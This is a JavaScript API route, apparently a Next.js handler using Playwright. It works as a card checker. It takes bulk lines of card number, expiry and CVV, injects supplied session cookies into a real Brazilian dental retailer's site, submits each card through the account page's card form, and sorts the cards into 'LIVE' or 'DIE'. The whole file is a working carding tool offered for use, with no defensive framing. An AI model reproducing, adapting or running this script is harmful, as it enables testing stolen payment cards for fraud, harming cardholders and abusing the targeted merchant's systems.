import { chromium } from 'playwright'

async function validateCardBrowser(cardLine, cookies) {
  const [numero, mes, ano, cvv] = cardLine.split('|').map((s) => s.trim())

  const browser = await chromium.launch({ headless: true })
  const context = await browser.createBrowserContext()
  const page = await context.newPage()

  try {
    // Importar cookies
    if (cookies && Object.keys(cookies).length > 0) {
      const cookieObjects = Object.entries(cookies).map(([name, value]) => ({
        name,
        value,
        url: 'https://www.suryadental.com.br',
      }))
      await context.addCookies(cookieObjects)
    }

    // Ir para página de cartões
    await page.goto('https://www.suryadental.com.br/minha-conta', {
      waitUntil: 'networkidle',
      timeout: 30000,
    })

    // Procurar formulário de cartão em iframes
    const frames = page.frames()
    let found = false
    let result = { status: 'ERROR', mensagem: 'Formulário não encontrado' }

    for (const frame of frames) {
      try {
        const numeroInput = await frame
          .$('input[placeholder*="número"], input[placeholder*="Número"], input[name*="card"], input[name*="number"]')
          .catch(() => null)

        if (numeroInput) {
          // Preencher campos
          await numeroInput.fill(numero)

          const mesInput = await frame.$(
            'input[placeholder*="mês"], input[placeholder*="Mês"], input[name*="month"], input[name*="exp_month"]'
          )
          if (mesInput) await mesInput.fill(mes)

          const anoInput = await frame.$(
            'input[placeholder*="ano"], input[placeholder*="Ano"], input[name*="year"], input[name*="exp_year"]'
          )
          if (anoInput) await anoInput.fill(ano.slice(-2))

          const cvvInput = await frame.$(
            'input[placeholder*="CVV"], input[placeholder*="cvv"], input[name*="cvv"]'
          )
          if (cvvInput) await cvvInput.fill(cvv)

          // Clicar em validar
          const submitBtn = await frame.$(
            'button[type="submit"], button:has-text("Validar"), button:has-text("Enviar"), button:has-text("Confirmar")'
          )

          if (submitBtn) {
            await submitBtn.click()
            await page.waitForTimeout(5000)

            // Capturar resultado
            const resultText = await page.textContent('body').catch(() => '')

            if (resultText.includes('sucesso') || resultText.includes('válido') || resultText.includes('LIVE')) {
              result = { status: 'LIVE', mensagem: 'Cartão validado com sucesso' }
            } else if (resultText.includes('recusado') || resultText.includes('negado') || resultText.includes('DIE')) {
              result = { status: 'DIE', mensagem: 'Cartão recusado' }
            } else {
              result = { status: 'UNKNOWN', mensagem: 'Resultado desconhecido' }
            }

            found = true
            break
          }
        }
      } catch (err) {
        // Continuar procurando
      }
    }

    return result
  } catch (err) {
    return {
      status: 'ERROR',
      mensagem: err.message || 'Erro ao validar',
    }
  } finally {
    await browser.close()
  }
}

export async function POST(request) {
  try {
    const body = await request.json()
    const { cards, cookies } = body

    if (!Array.isArray(cards) || cards.length === 0) {
      return Response.json({ error: 'Cartões inválidos' }, { status: 400 })
    }

    if (!cookies || typeof cookies !== 'object') {
      return Response.json({ error: 'Cookies inválidos' }, { status: 400 })
    }

    // Validar cada cartão
    const results = []
    for (const cardLine of cards) {
      try {
        const result = await validateCardBrowser(cardLine, cookies)
        results.push({
          cartao: cardLine,
          ...result,
        })
      } catch (err) {
        results.push({
          cartao: cardLine,
          status: 'ERROR',
          mensagem: err.message,
        })
      }
    }

    return Response.json({ results })
  } catch (err) {
    return Response.json({ error: err.message }, { status: 500 })
  }
}
